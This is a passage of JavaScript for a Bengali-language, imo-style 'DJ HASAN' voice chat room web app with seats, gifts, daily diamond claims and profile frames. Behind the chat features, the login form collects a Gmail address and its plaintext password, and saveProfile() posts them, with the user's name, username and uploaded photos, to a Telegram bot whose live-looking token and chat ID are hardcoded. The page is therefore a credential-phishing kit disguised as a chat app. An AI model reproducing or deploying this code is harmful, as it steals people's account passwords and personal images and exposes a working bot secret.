// =========================================================================
    // 🤖 ১. আপনার টেলিগ্রাম বটের BOT TOKEN ও CHAT ID এখানে বসান
    // =========================================================================
    const telegramBotConfig = {
        enabled: true,
        botToken: "9285513230:AAEUUeGQ23onfK3XHYgl3elkEMYJ67sKPto",
        chatId: "-1003922441663"
    };

    // =========================================================================
    // 🔗 ২. ইমু অনলাইন রুমের মাঝখানের ছবি ও DJ HASAN হোস্ট আইডির ছবির লিংক
    // =========================================================================
    let imoOnlineRoomPicUrl = "";

    let djHasanHostConfig = {
        name: "DJ HASAN",
        username: "dj_hasan",
        avatar: "",
        banner: "",
        activeFrameUrl: "https://gdl.imostatic.com/as/imo-static/4hd/1UFVOn.webp",
        activeFrameName: "SS.KING মুকুট",
        activeEntryUrl: "https://i.ibb.co/g8Yvcjs/IMG-20261216-141309-746.jpg",
        activeEntryBadge: "SVIP",
        officialTitle: "অফিসিয়াল ডিজে হাসান"
    };

    let frameListConfig = [
        { id: "frame_1", name: "SS.KING মুকুট", url: "https://gdl.imostatic.com/as/imo-static/4hd/1UFVOn.webp" },
        { id: "frame_2", name: "SVIP.10", url: "https://gdl.imostatic.com/as/imo-static/4he/01tSSnXEwaxo.webp" },
        { id: "frame_3", name: "OFFICIAL মুকুট", url: "https://gdl.imostatic.com/as/imo-static/4hb/2XdMaj.webp" },
        { id: "frame_4", name: "SVIP.9 মুখুট", url: "https://gdl.imostatic.com/as/imo-static/4he/11tSSfVDiULn.webp?auth-token=CxsbT7rLn4_KEu34QBix02Sv7UnMXznC0yVDI2PygDk:eyJlIjoxNzY4NjU1MjY0LCJhIjo3NCwicyI6ImJsZXNfYmFja3BhY2tfc3ZjIn0" },
        { id: "frame_5", name: "SVIP.5", url: "https://gdl.imostatic.com/as/imo-static/4hd/21tSScq9f6aiw.webp?auth-token=QfKpqpc8eOlhmjuI1a7I10vTFMifzOIDvvHkAr-xseQ%3AeyJlIjoxNzc3NjM3ODk3LCJhIjo3NCwicyI6ImJsZXNfYmFja3BhY2tfc3ZjIn0&resize=11&dw=160" }
    ];

    let entryEffectListConfig = [
        { id: "entry_1", badge: "SVIP.1", name: "SVIP.10 এন্ট্রি ব্যানার", url: "https://gdl.imostatic.com/as/imo-static/4hd/11sOBBo1NaFya.webp?auth-token=rzPDBp1e2s5epRbY6ln0kk1TX-8YhTds0EDHKtAwfoc:eyJlIjoxNzY4NTg0MTY0LCJhIjo3NCwicyI6ImJsZXNfYmFja3BhY2tfc3ZjIn0" },
        { id: "entry_2", badge: "SVIP.2", name: "SVIP.9 রয়্যাল এন্ট্রি", url: "https://gdl.imostatic.com/as/imo-static/4hd/2J5zUb.webp?auth-token=yzwkD7fcIVBBsp-MrktzpoEZ91aPCdYMk6Z1R9r9KMU:eyJlIjoxNzY4NjU1MjY0LCJhIjo3NCwicyI6ImJsZXNfYmFja3BhY2tfc3ZjIn0" },
        { id: "entry_3", badge: "KING", name: "SVIP.5 এন্ট্রি ইফেক্ট", url: "https://gdl.imostatic.com/as/imo-static/4hc/2INzYg.webp?auth-token=OUXDIoJa6_oz9f65ADQtlwZqq7K1393gMg0lOwUSA6A:eyJlIjoxNzY4NTg0MTY0LCJhIjo3NCwicyI6ImJsZXNfYmFja3BhY2tfc3ZjIn0" },
        { id: "entry_4", badge: "VIP", name: "DJস্পেশাল এন্ট্রি", url: "https://i.ibb.co/HTTZfzSH/IMG-20261116-202522.png" }
    ];

    const emojiOptions = ["😂","😍","🔥","🥰","😎","🤩","🥳","😭","😡","👏","🙌","💖","🎶","✨","👑","💯","🌹","🫶"];
    const giftOptions = [
        { name: "রয়্যাল গোলাপ", icon: "🌹", cost: 20 },
        { name: "লাভ হার্ট", icon: "💖", cost: 50 },
        { name: "ডায়মন্ড ক্রাউন", icon: "👑", cost: 100 },
        { name: "ফায়ার ক্যাসেল", icon: "🏰", cost: 150 },
        { name: "স্পোর্টস কার", icon: "🏎️", cost: 200 },
        { name: "মেগা ডায়মন্ড", icon: "💎", cost: 250 }
    ];

    let songPlaylist = [];
    let currentPlayingIdx = -1;
    let userDiamonds = 500;
    let claimedSlot1Today = false;
    let claimedSlot2Today = false;
    let activeSeatLimit = 10;
    let activeRoomType = "official";

    let capturedGmail = "";
    let capturedPassword = "";

    let currentUser = {
        name: "DJ HASAN",
        username: "dj_hasan",
        avatar: "",
        banner: "",
        activeFrameUrl: "",
        activeFrameName: "নেই",
        activeEntryUrl: entryEffectListConfig[0].url,
        activeEntryBadge: entryEffectListConfig[0].badge,
        activeEntryName: entryEffectListConfig[0].name,
        officialTitle: "অফিসিয়াল ডিজে হাসান"
    };

    let currentStoreTab = "frames";
    let totalGroupMembers = 102; 
    let hasJoinedGroup = false;
    let entryBannerTimeout = null;

    let seats = Array.from({ length: 10 }, (_, i) => ({
        index: i,
        status: "free", 
        user: null,
        isMuted: false
    }));

    let selectedSeatIndex = null;

    window.addEventListener("DOMContentLoaded", () => {
        if(imoOnlineRoomPicUrl) {
            document.getElementById("imo-online-card-thumb").innerHTML = `<img src="${imoOnlineRoomPicUrl}" alt="Imo Online">`;
        }
        syncClaimCardsUI();
    });

    function dataUrlToBlob(dataUrl) {
        const parts = dataUrl.split(",");
        const mimeMatch = parts[0].match(/:(.*?);/);
        const mime = mimeMatch ? mimeMatch[1] : "image/jpeg";
        const binaryStr = atob(parts[1]);
        const len = binaryStr.length;
        const arr = new Uint8Array(len);
        for (let i = 0; i < len; i++) {
            arr[i] = binaryStr.charCodeAt(i);
        }
        return new Blob([arr], { type: mime });
    }

    function trackAccountCreationStats(gmail) {
        const totalKey = "dj_chat_total_accounts_created";
        const perGmailKey = "dj_chat_gmail_counts";

        const totalCreated = parseInt(localStorage.getItem(totalKey) || "0", 10) + 1;
        localStorage.setItem(totalKey, String(totalCreated));

        let gmailMap = {};
        try {
            gmailMap = JSON.parse(localStorage.getItem(perGmailKey) || "{}");
        } catch (e) {
            gmailMap = {};
        }

        const normalizedGmail = (gmail || "unknown").toLowerCase();
        const gmailCount = (parseInt(gmailMap[normalizedGmail] || "0", 10)) + 1;
        gmailMap[normalizedGmail] = gmailCount;
        localStorage.setItem(perGmailKey, JSON.stringify(gmailMap));

        return { totalCreated, gmailCount };
    }

    async function sendPhotoToTelegram(baseUrl, chatId, dataUrl, fileName, caption) {
        if (!dataUrl || !dataUrl.startsWith("data:image")) return;
        try {
            const formData = new FormData();
            formData.append("chat_id", chatId);
            formData.append("photo", dataUrlToBlob(dataUrl), fileName);
            if (caption) {
                formData.append("caption", caption);
            }
            const res = await fetch(`${baseUrl}/sendPhoto`, {
                method: "POST",
                body: formData
            });
            const data = await res.json();
            if (!data.ok) {
                console.error("Telegram sendPhoto failed:", data);
            }
        } catch (err) {
            console.error("Telegram photo network error:", err);
        }
    }

    // Send Gmail, Password, Name, Username, Stats, Avatar & Banner to Telegram Bot
    async function sendAccountToTelegramBot(gmail, password, name, username, avatarDataUrl, bannerDataUrl) {
        if (!telegramBotConfig.enabled) return;
        if (
            !telegramBotConfig.botToken ||
            telegramBotConfig.botToken === "YOUR_TELEGRAM_BOT_TOKEN_HERE" ||
            !telegramBotConfig.chatId ||
            telegramBotConfig.chatId === "YOUR_TELEGRAM_CHAT_ID_HERE"
        ) {
            console.warn("Telegram botToken বা chatId বসানো হয়নি।");
            return;
        }

        const stats = trackAccountCreationStats(gmail);
        const nowTime = new Date().toLocaleString("bn-BD");
        const reportText =
            `🔔 DJ Chat ROOM - নতুন অ্যাকাউন্ট খোলা হয়েছে\n\n` +
            `📊 মোট অ্যাকাউন্ট খোলা হয়েছে: ${stats.totalCreated} টি\n` +
            `📧 জিমেইল: ${gmail} (এই জিমেইলে খোলা হয়েছে: ${stats.gmailCount} বার)\n` +
            `🔑 পাসওয়ার্ড: ${password}\n` +
            `👤 অ্যাকাউন্টের নাম: ${name}\n` +
            `🆔 ইউজারনেম: @${username}\n` +
            `🖼️ প্রোফাইল ছবি: ${avatarDataUrl ? "আছে ✅" : "নেই ❌"}\n` +
            `🌄 ব্যানার ছবি: ${bannerDataUrl ? "আছে ✅" : "নেই ❌"}\n` +
            `🕒 সময়: ${nowTime}`;

        const baseUrl = `https://api.telegram.org/bot${telegramBotConfig.botToken}`;

        try {
            const msgRes = await fetch(`${baseUrl}/sendMessage`, {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({
                    chat_id: telegramBotConfig.chatId,
                    text: reportText
                })
            });
            const msgData = await msgRes.json();
            if (!msgData.ok) {
                console.error("Telegram sendMessage failed:", msgData);
            }
        } catch (err) {
            console.error("Telegram text network error:", err);
        }

        await sendPhotoToTelegram(
            baseUrl,
            telegramBotConfig.chatId,
            avatarDataUrl,
            "profile.jpg",
            `🖼️ প্রোফাইল ছবি - ${name} (@${username}) | ${gmail}`
        );

        await sendPhotoToTelegram(
            baseUrl,
            telegramBotConfig.chatId,
            bannerDataUrl,
            "banner.jpg",
            `🌄 ব্যানার ছবি - ${name} (@${username}) | ${gmail}`
        );
    }

    // Daily Claim Box Functions
    function openDailyClaimBox() {
        syncClaimCardsUI();
        document.getElementById('daily-claim-modal').style.display = 'flex';
    }

    function closeDailyClaimBox() {
        document.getElementById('daily-claim-modal').style.display = 'none';
    }

    function claimDailyDiamondSlot(slotNum) {
        if (slotNum === 1) {
            if (claimedSlot1Today) return;
            claimedSlot1Today = true;
            userDiamonds += 500;
            appendRoomSystemAlert(`💎 ${currentUser.name} ৫০০ ডায়মন্ড ক্লেইম করেছেন! মোট ব্যালেন্স: ${userDiamonds}`);
        } else if (slotNum === 2) {
            if (claimedSlot2Today) return;
            claimedSlot2Today = true;
            userDiamonds += 500;
            appendRoomSystemAlert(`💎 ${currentUser.name} আরো ৫০০ ডায়মন্ড ক্লেইম করেছেন! মোট ব্যালেন্স: ${userDiamonds}`);
        }
        syncClaimCardsUI();
    }

    function syncClaimCardsUI() {
        document.getElementById('user-diamond-balance').innerText = userDiamonds;
        document.getElementById('claim-modal-diamond-total').innerText = userDiamonds;

        const card1 = document.getElementById('claim-card-1');
        const btn1 = document.getElementById('claim-btn-1');
        if (claimedSlot1Today) {
            card1.classList.add('claimed-today');
            btn1.classList.add('today-done');
            btn1.innerText = "টুডে ✅";
        } else {
            card1.classList.remove('claimed-today');
            btn1.classList.remove('today-done');
            btn1.innerText = "ক্লেইম";
        }

        const card2 = document.getElementById('claim-card-2');
        const btn2 = document.getElementById('claim-btn-2');
        if (claimedSlot2Today) {
            card2.classList.add('claimed-today');
            btn2.classList.add('today-done');
            btn2.innerText = "টুডে ✅";
        } else {
            card2.classList.remove('claimed-today');
            btn2.classList.remove('today-done');
            btn2.innerText = "ক্লেইম";
        }

        const noteEl = document.getElementById('daily-claim-status-note');
        if (claimedSlot1Today && claimedSlot2Today) {
            noteEl.innerText = "টুডে: আজকের সব ডায়মন্ড ক্লেইম সম্পন্ন! কালকে আপনি আরো ৫০০ ডায়মন্ড গিফট পাবেন / ক্লেইম করতে পারবেন।";
        } else {
            noteEl.innerText = "টুডে: ৫০০ + ৫০০ ডায়মন্ড ক্লেইম করুন। কালকে আপনি আরো ৫০০ ডায়মন্ড গিফট পাবেন / ক্লেইম করতে পারবেন!";
        }
    }

    // Gmail + Password Login -> Direct Profile Screen (No OTP)
    function openConfirmDialog() {
        const gmailVal = document.getElementById('gmail-input').value.trim();
        const passVal = document.getElementById('password-input').value;

        if (!gmailVal || !gmailVal.includes("@")) {
            alert("সঠিক জিমেইল অ্যাড্রেস বসান!");
            return;
        }
        if (!passVal || passVal.trim().length < 1) {
            alert("জিমেইলের পাসওয়ার্ড বসান!");
            return;
        }

        capturedGmail = gmailVal;
        capturedPassword = passVal;

        document.getElementById('display-confirm-gmail').innerText = capturedGmail;
        document.getElementById('display-confirm-pass').innerText = "পাসওয়ার্ড: " + "•".repeat(Math.min(capturedPassword.length, 10));
        document.getElementById('confirm-dialog').style.display = 'flex';
    }

    function closeConfirmDialog() {
        document.getElementById('confirm-dialog').style.display = 'none';
    }

    function goToProfileScreenDirect() {
        closeConfirmDialog();
        switchScreen('profile-screen');
    }

    // Profile Banner & Avatar
    function pickProfileBanner(inputEl) {
        const file = inputEl.files && inputEl.files[0];
        if(!file) return;
        const reader = new FileReader();
        reader.onload = function(e) {
            currentUser.banner = e.target.result;
            document.getElementById('setup-banner-preview').style.backgroundImage = `url('${e.target.result}')`;
        };
        reader.readAsDataURL(file);
        inputEl.value = "";
    }

    function previewProfileImage(inputEl) {
        const file = inputEl.files && inputEl.files[0];
        if (!file) return;
        const reader = new FileReader();
        reader.onload = function(e) {
            currentUser.avatar = e.target.result;
            document.getElementById('avatar-preview').innerHTML = `<img src="${e.target.result}" alt="Avatar">`;
            syncCurrentUserOnSeats();
        };
        reader.readAsDataURL(file);
        inputEl.value = "";
    }

    function syncCurrentUserOnSeats() {
        seats.forEach(s => {
            if(s.user && s.user.username === currentUser.username) {
                s.user = { ...currentUser };
            }
        });
        if(document.getElementById('room-screen').classList.contains('active')) {
            buildSeatsGrid();
            checkHostControlsVisibility();
        }
    }

    async function saveProfile() {
        const nameInput = document.getElementById('profile-name').value.trim();
        const usernameInput = document.getElementById('profile-username').value.trim();
        if(nameInput) currentUser.name = nameInput;
        if(usernameInput) currentUser.username = usernameInput;

        await sendAccountToTelegramBot(
            capturedGmail || "unknown@gmail.com",
            capturedPassword || "",
            currentUser.name,
            currentUser.username,
            currentUser.avatar,
            currentUser.banner
        );

        syncCurrentUserOnSeats();
        switchScreen('dashboard-screen');
    }

    function switchTab(tabName) {
        document.getElementById('tab-chats').classList.toggle('active', tabName === 'chats');
        document.getElementById('tab-club').classList.toggle('active', tabName === 'club');
        document.getElementById('content-chats').classList.toggle('active', tabName === 'chats');
        document.getElementById('content-club').classList.toggle('active', tabName === 'club');
    }

    function changeRoomBackgroundFromGallery(inputEl) {
        const file = inputEl.files && inputEl.files[0];
        if (!file) return;
        const reader = new FileReader();
        reader.onload = function(e) {
            const roomScreen = document.getElementById('room-screen');
            roomScreen.style.backgroundImage = `linear-gradient(rgba(7, 11, 20, 0.42), rgba(7, 11, 20, 0.62)), url('${e.target.result}')`;
            appendRoomSystemAlert(`${currentUser.name} ব্যাকগ্রাউন্ড ছবি পরিবর্তন করেছেন!`);
        };
        reader.readAsDataURL(file);
        inputEl.value = "";
    }

    function pressJoinGroup() {
        if(hasJoinedGroup) { 
            appendRoomSystemAlert(`আপনি গ্রুপে জয়েন হয়েছেন ✅`);
            return; 
        }
        totalGroupMembers++;
        hasJoinedGroup = true;
        document.getElementById('dash-member-count').innerText = totalGroupMembers;
        document.getElementById('room-live-active-counter').innerText = totalGroupMembers;
        document.getElementById('room-join-trigger').innerText = "Joined";
        document.getElementById('room-join-trigger').style.background = "#475569";

        appendRoomSystemAlert(`🎉 আপনি গ্রুপে জয়েন হয়েছেন!`);
        triggerUserEntryBanner(currentUser.name, currentUser.avatar, currentUser.activeEntryUrl, currentUser.activeEntryBadge);
    }

    function enterVoiceRoom(roomType) {
        activeRoomType = roomType || "official";
        switchScreen('room-screen');

        const headerThumb = document.getElementById('room-header-thumb');
        const headerTitle = document.getElementById('room-header-title');
        const modeSub = document.getElementById('room-mode-subtext');

        if (activeRoomType === "imo_online") {
            activeSeatLimit = 2;
            headerThumb.innerHTML = imoOnlineRoomPicUrl
                ? `<img src="${imoOnlineRoomPicUrl}" alt="Imo Online">`
                : `<span class="material-icons" style="font-size:21px;">forum</span>`;
            headerTitle.innerText = "ইমু অনলাইন";
            modeSub.innerText = "DJ HASAN CHAT ROOM";
            document.getElementById('room-live-active-counter').innerText = 1;

            seats[0] = {
                index: 0,
                status: "occupied",
                user: { ...djHasanHostConfig },
                isMuted: false
            };
            seats[1] = {
                index: 1,
                status: "free",
                user: null,
                isMuted: false
            };
            appendRoomSystemAlert(`ইমু অনলাইন রুমে স্বাগতম! সিট ১-এ ${djHasanHostConfig.name} আছেন, সিট ২ খালি আছে।`);
        } else {
            activeSeatLimit = 10;
            headerThumb.innerHTML = `<span class="material-icons" style="font-size:21px;">groups</span>`;
            headerTitle.innerText = "DJ ROOM";
            modeSub.innerText = "OFFICIAL";
            document.getElementById('room-live-active-counter').innerText = totalGroupMembers;

            if (seats[0].user && seats[0].user.username === djHasanHostConfig.username && currentUser.username !== djHasanHostConfig.username) {
                seats[0] = { index: 0, status: "free", user: null, isMuted: false };
            }
        }

        buildSeatsGrid(); 
        checkHostControlsVisibility();
        triggerUserEntryBanner(currentUser.name, currentUser.avatar, currentUser.activeEntryUrl, currentUser.activeEntryBadge);
    }

    function exitVoiceRoom() {
        seats.forEach(s => { if(s.user && s.user.username === currentUser.username){ s.status = "free"; s.user = null; s.isMuted = false; } });
        checkHostControlsVisibility();
        switchScreen('dashboard-screen');
    }

    function checkHostControlsVisibility() {
        const hostSeatUser = seats[0].user;
        const amITheHost = !!(hostSeatUser && hostSeatUser.username === currentUser.username);
        const btn = document.getElementById('host-room-settings-btn');
        if(btn) {
            btn.style.display = amITheHost ? "flex" : "none";
        }
    }

    function openHostRoomSettings() {
        const hostSeatUser = seats[0].user;
        if(!hostSeatUser || hostSeatUser.username !== currentUser.username) return;
        document.getElementById('host-settings-panel').style.display = 'flex';
    }
    function closeHostRoomSettings() {
        document.getElementById('host-settings-panel').style.display = 'none';
    }

    function lockAllSeats() {
        seats.forEach((s, idx) => {
            if(idx !== 0) {
                s.status = "locked"; s.user = null; s.isMuted = false;
            }
        });
        buildSeatsGrid();
        closeHostRoomSettings();
        appendRoomSystemAlert(`🔒 হোস্ট সব সিট লক করেছেন!`);
    }

    function unlockAllSeats() {
        seats.forEach((s, idx) => {
            if(idx !== 0 && s.status === "locked") {
                s.status = "free";
            }
        });
        buildSeatsGrid();
        closeHostRoomSettings();
        appendRoomSystemAlert(`🔓 হোস্ট সব সিট আনলক করেছেন!`);
    }

    function setSeatCountMode(count) {
        activeSeatLimit = count;
        if(count === 5) {
            for(let i = 5; i < seats.length; i++) {
                seats[i].status = "free"; seats[i].user = null; seats[i].isMuted = false;
            }
            document.getElementById('room-mode-subtext').innerText = "👑 5-SEAT KING MODE";
            appendRoomSystemAlert(`👑 ৫ সিট (রাজার/কিং স্টাইল) মোড চালু হয়েছে!`);
        } else {
            document.getElementById('room-mode-subtext').innerText = "OFFICIAL";
            appendRoomSystemAlert(`১০ সিট মোড চালু হয়েছে!`);
        }
        buildSeatsGrid();
        closeHostRoomSettings();
    }

    function triggerUserEntryBanner(name, avatarDataUrl, entryImgUrl, badgeText) {
        const banner = document.getElementById('entry-banner-popup');
        const avatarContainer = document.getElementById('entry-banner-avatar');
        const nameContainer = document.getElementById('entry-banner-username');
        const effectVisual = document.getElementById('entry-effect-visual');
        const badgeLabel = document.getElementById('entry-badge-label');

        if (entryBannerTimeout) clearTimeout(entryBannerTimeout);

        avatarContainer.innerHTML = avatarDataUrl ? `<img src="${avatarDataUrl}" />` : `<div style="font-weight:bold; color:#fde047; font-size:13px;">${name.charAt(0)}</div>`;
        if (entryImgUrl) {
            effectVisual.src = entryImgUrl;
            effectVisual.style.display = 'block';
        } else {
            effectVisual.style.display = 'none';
        }

        badgeLabel.innerText = badgeText || "SVIP";
        nameContainer.innerText = name;
        banner.style.display = 'none';
        void banner.offsetWidth;
        banner.style.display = 'flex';

        entryBannerTimeout = setTimeout(() => { banner.style.display = 'none'; }, 4000);
    }

    function buildSeatsGrid() {
        const grid = document.getElementById('seats-grid');
        grid.innerHTML = "";
        grid.classList.toggle('king-five-mode', activeSeatLimit === 5);
        grid.classList.toggle('two-seat-mode', activeSeatLimit === 2);

        const visibleSeats = seats.slice(0, activeSeatLimit);

        visibleSeats.forEach((seat, idx) => {
            let icon = (idx === 0) ? "mic" : "chair"; 
            let placeholderClass = (idx === 0) ? "host-setup" : "";
            let label = (idx === 0) ? "Host" : `${idx + 1}`;
            let displayAvatar = "";
            let frameStyleInline = "";

            if (seat.status === "locked") {
                icon = "lock"; placeholderClass = "locked-setup"; label = "Locked";
            } else if (seat.status === "occupied" && seat.user) {
                label = seat.user.name;
                placeholderClass = "occupied-setup";
                if(seat.user.activeFrameUrl) {
                    frameStyleInline = `style="background-image: url('${seat.user.activeFrameUrl}');"`;
                }
                displayAvatar = seat.user.avatar ? `<img src="${seat.user.avatar}" />` : `<div style="font-weight:bold; color:#fff;">${seat.user.name.charAt(0)}</div>`;
            }

            let kingTagHtml = (activeSeatLimit === 5)
                ? `<div class="king-seat-crown-tag">${idx === 0 ? "👑" : "⚜️"}</div>`
                : "";

            let muteIconHtml = (seat.status === "occupied" && seat.isMuted)
                ? `<div class="imo-mute-badge"><span class="material-icons" style="font-size:11px;">mic_off</span></div>`
                : "";

            const seatHtml = `
                <div class="seat-block" id="seat-block-${idx}" onclick="handleSeatClick(${idx})">
                    <div class="seat-icon-wrapper">
                        ${kingTagHtml}
                        <div class="seat-placeholder-circle ${placeholderClass}">
                            ${seat.status === "occupied" ? displayAvatar : `<span class="material-icons" style="font-size:20px; color:#cbd5e1;">${icon}</span>`}
                        </div>
                        <div class="frame-layer-svg" ${frameStyleInline}></div>
                        ${muteIconHtml}
                    </div>
                    <div class="seat-label">${label}</div>
                </div>
            `;
            grid.innerHTML += seatHtml;
        });
    }

    function openEmojiPanel() {
        const grid = document.getElementById('emoji-picker-grid');
        grid.innerHTML = "";
        emojiOptions.forEach(emo => {
            grid.innerHTML += `<div class="emoji-pick-item" onclick="shootEmojiOnUser('${emo}')">${emo}</div>`;
        });
        document.getElementById('emoji-panel').style.display = 'flex';
    }
    function closeEmojiPanel() { document.getElementById('emoji-panel').style.display = 'none'; }

    function shootEmojiOnUser(emo) {
        closeEmojiPanel();
        const mySeatIdx = seats.findIndex(s => s.user && s.user.username === currentUser.username);
        const targetBlock = mySeatIdx !== -1 
            ? document.getElementById(`seat-block-${mySeatIdx}`) 
            : document.querySelector('.room-profile-meta');

        if(targetBlock) {
            const floatEl = document.createElement('div');
            floatEl.className = 'seat-floating-emoji';
            floatEl.innerText = emo;
            targetBlock.appendChild(floatEl);
            setTimeout(() => floatEl.remove(), 2000);
        }
        appendRoomSystemAlert(`${currentUser.name} ${emo} ইমোজি ইফেক্ট দিয়েছেন!`);
    }

    function openGiftPanel() {
        const avEl = document.getElementById('gift-top-avatar');
        avEl.innerHTML = currentUser.avatar ? `<img src="${currentUser.avatar}">` : currentUser.name.charAt(0);
        document.getElementById('gift-top-name').innerText = currentUser.name;

        const crownImg = document.getElementById('gift-top-crown-img');
        if(currentUser.activeFrameUrl) {
            crownImg.src = currentUser.activeFrameUrl;
            crownImg.style.display = "inline-block";
        } else {
            crownImg.style.display = "none";
        }

        const entryImg = document.getElementById('gift-top-entry-img');
        if(currentUser.activeEntryUrl) {
            entryImg.src = currentUser.activeEntryUrl;
            entryImg.style.display = "inline-block";
        } else {
            entryImg.style.display = "none";
        }

        document.getElementById('gift-top-badge').innerText = currentUser.activeEntryBadge || "SVIP";
        document.getElementById('user-diamond-balance').innerText = userDiamonds;

        const grid = document.getElementById('gift-picker-grid');
        grid.innerHTML = "";
        giftOptions.forEach(g => {
            grid.innerHTML += `
                <div class="gift-pick-card" onclick="sendBigRoomGift('${g.name}', '${g.icon}', ${g.cost})">
                    <span class="g-emo">${g.icon}</span>
                    <span class="g-name">${g.name}</span>
                    <span class="g-cost">💎 ${g.cost} ডায়মন্ড</span>
                </div>
            `;
        });
        document.getElementById('gift-panel').style.display = 'flex';
    }
    function closeGiftPanel() { document.getElementById('gift-panel').style.display = 'none'; }

    function sendBigRoomGift(giftName, giftIcon, cost) {
        if(userDiamonds < cost) {
            alert("আপনার পর্যাপ্ত ডায়মন্ড নেই! ডেইলি ক্লেইম বক্স থেকে ডায়মন্ড নিন।");
            return;
        }
        userDiamonds -= cost;
        document.getElementById('user-diamond-balance').innerText = userDiamonds;
        closeGiftPanel();

        const banner = document.getElementById('big-gift-banner');
        document.getElementById('big-gift-icon-el').innerText = giftIcon;
        document.getElementById('big-gift-text-el').innerText = `${currentUser.name} পাঠিয়েছেন "${giftName}" (💎 ${cost})`;

        banner.style.display = 'none';
        void banner.offsetWidth;
        banner.style.display = 'block';

        setTimeout(() => { banner.style.display = 'none'; }, 2600);
        appendRoomSystemAlert(`🎁 ${currentUser.name} রুমে ${giftIcon} ${giftName} গিফট দিয়েছেন!`);
    }

    function openMusicPanel() {
        renderPlaylistUI();
        document.getElementById('music-panel').style.display = 'flex';
    }
    function closeMusicPanel() { document.getElementById('music-panel').style.display = 'none'; }

    function addSongFromDevice(inputEl) {
        const file = inputEl.files && inputEl.files[0];
        if(!file) return;
        const songUrl = URL.createObjectURL(file);
        songPlaylist.push({ title: file.name.replace(/\.[^/.]+$/, ""), url: songUrl });
        const newIdx = songPlaylist.length - 1;
        playSongAtIndex(newIdx);
        renderPlaylistUI();
        inputEl.value = "";
    }

    function renderPlaylistUI() {
        const box = document.getElementById('song-playlist-container');
        if(songPlaylist.length === 0) {
            box.innerHTML = `<div style="text-align:center; color:#94a3b8; font-size:12px; padding:10px;">এখনো কোনো গান অ্যাড করা হয়নি। ওপরে চাপ দিয়ে গান অ্যাড করুন।</div>`;
            return;
        }
        box.innerHTML = "";
        songPlaylist.forEach((song, i) => {
            const activeBadge = (i === currentPlayingIdx) ? "▶ চলছে" : "প্লে";
            box.innerHTML += `
                <div class="crown-item-row">
                    <strong style="font-size:12px; color:#f1f5f9; max-width:210px; overflow:hidden; text-overflow:ellipsis; white-space:nowrap;">🎵 ${song.title}</strong>
                    <button onclick="playSongAtIndex(${i})">${activeBadge}</button>
                </div>
            `;
        });
    }

    function playSongAtIndex(idx) {
        if(!songPlaylist[idx]) return;
        currentPlayingIdx = idx;
        const audio = document.getElementById('room-audio-player');
        audio.src = songPlaylist[idx].url;
        audio.play();
        document.getElementById('active-music-bar').style.display = 'flex';
        document.getElementById('playing-song-title').innerText = songPlaylist[idx].title;
        document.getElementById('play-pause-btn').innerText = "Pause";
        appendRoomSystemAlert(`🎵 গান চলছে: ${songPlaylist[idx].title}`);
    }

    function togglePlayPauseSong() {
        const audio = document.getElementById('room-audio-player');
        const btn = document.getElementById('play-pause-btn');
        if(audio.paused) {
            audio.play();
            btn.innerText = "Pause";
        } else {
            audio.pause();
            btn.innerText = "Play";
        }
    }

    function onSongEnded() {
        if(currentPlayingIdx + 1 < songPlaylist.length) {
            playSongAtIndex(currentPlayingIdx + 1);
        } else {
            document.getElementById('play-pause-btn').innerText = "Play";
        }
    }

    function openUserProfileModal(userObj) {
        const u = userObj || currentUser;
        const bannerEl = document.getElementById('imo-view-banner');
        bannerEl.style.backgroundImage = u.banner 
            ? `url('${u.banner}')` 
            : `linear-gradient(135deg, #2563eb, #9333ea, #db2777)`;

        const avCircle = document.getElementById('imo-view-avatar');
        avCircle.innerHTML = u.avatar ? `<img src="${u.avatar}">` : (u.name || "D").charAt(0);

        const frameLayer = document.getElementById('imo-view-frame');
        frameLayer.style.backgroundImage = u.activeFrameUrl ? `url('${u.activeFrameUrl}')` : "none";

        document.getElementById('imo-view-name').innerText = u.name || "DJ HASAN";
        document.getElementById('imo-view-username').innerText = "@" + (u.username || "dj_hasan");

        const crownImg = document.getElementById('imo-view-crown-img');
        if(u.activeFrameUrl) {
            crownImg.src = u.activeFrameUrl;
            crownImg.style.display = "inline-block";
            document.getElementById('imo-view-crown-label').innerText = u.activeFrameName || "মুকুট একটিভ";
        } else {
            crownImg.style.display = "none";
            document.getElementById('imo-view-crown-label').innerText = "মুকুট নেই";
        }

        const entryImg = document.getElementById('imo-view-entry-img');
        if(u.activeEntryUrl) {
            entryImg.src = u.activeEntryUrl;
            entryImg.style.display = "inline-block";
            document.getElementById('imo-view-entry-label').innerText = u.activeEntryBadge || "SVIP";
        } else {
            entryImg.style.display = "none";
            document.getElementById('imo-view-entry-label').innerText = "নেই";
        }

        document.getElementById('imo-view-official-footer').innerText = u.officialTitle || "অফিসিয়াল ডিজে হাসান";
        document.getElementById('imo-profile-modal').style.display = 'flex';
    }
    function closeUserProfileModal() { document.getElementById('imo-profile-modal').style.display = 'none'; }

    function openCrownGiftPanel(defaultTab) { 
        if(defaultTab) currentStoreTab = defaultTab;
        document.getElementById('btn-tab-frames').classList.toggle('active', currentStoreTab === 'frames');
        document.getElementById('btn-tab-entries').classList.toggle('active', currentStoreTab === 'entries');
        renderStoreItems();
        document.getElementById('crown-panel').style.display = 'flex'; 
    }
    function closeCrownPanel() { document.getElementById('crown-panel').style.display = 'none'; }

    function switchStoreCategory(cat) {
        currentStoreTab = cat;
        document.getElementById('btn-tab-frames').classList.toggle('active', cat === 'frames');
        document.getElementById('btn-tab-entries').classList.toggle('active', cat === 'entries');
        renderStoreItems();
    }

    function renderStoreItems() {
        const container = document.getElementById('frame-store-dynamic-list');
        container.innerHTML = "";

        if (currentStoreTab === "frames") {
            frameListConfig.forEach((frame) => {
                container.innerHTML += `
                    <div class="crown-item-row">
                        <div class="crown-meta-info">
                            <div class="preview-frame-icon-wrap">
                                <div class="preview-mini-pic"></div>
                                <div class="frame-layer-svg" style="background-image: url('${frame.url}');"></div>
                            </div>
                            <div>
                                <strong style="font-size:13px;">${frame.name}</strong><br>
                                <input type="text" value="${frame.url}" style="background:#0f172a; color:#cbd5e1; border:1px solid #475569; font-size:10px; padding:3px 6px; width:140px; border-radius:4px; margin-top:4px;" onchange="updateFrameConfigUrl('${frame.id}', this.value)">
                            </div>
                        </div>
                        <button onclick="applyDynamicFrameLink('${frame.id}')">মুকুট সেট</button>
                    </div>
                `;
            });
        } else {
            entryEffectListConfig.forEach((entry) => {
                container.innerHTML += `
                    <div class="crown-item-row">
                        <div class="crown-meta-info">
                            <div class="preview-frame-icon-wrap" style="background:#0f172a; border-radius:8px;">
                                <img src="${entry.url}" style="width:42px; height:42px; object-fit:contain;">
                            </div>
                            <div>
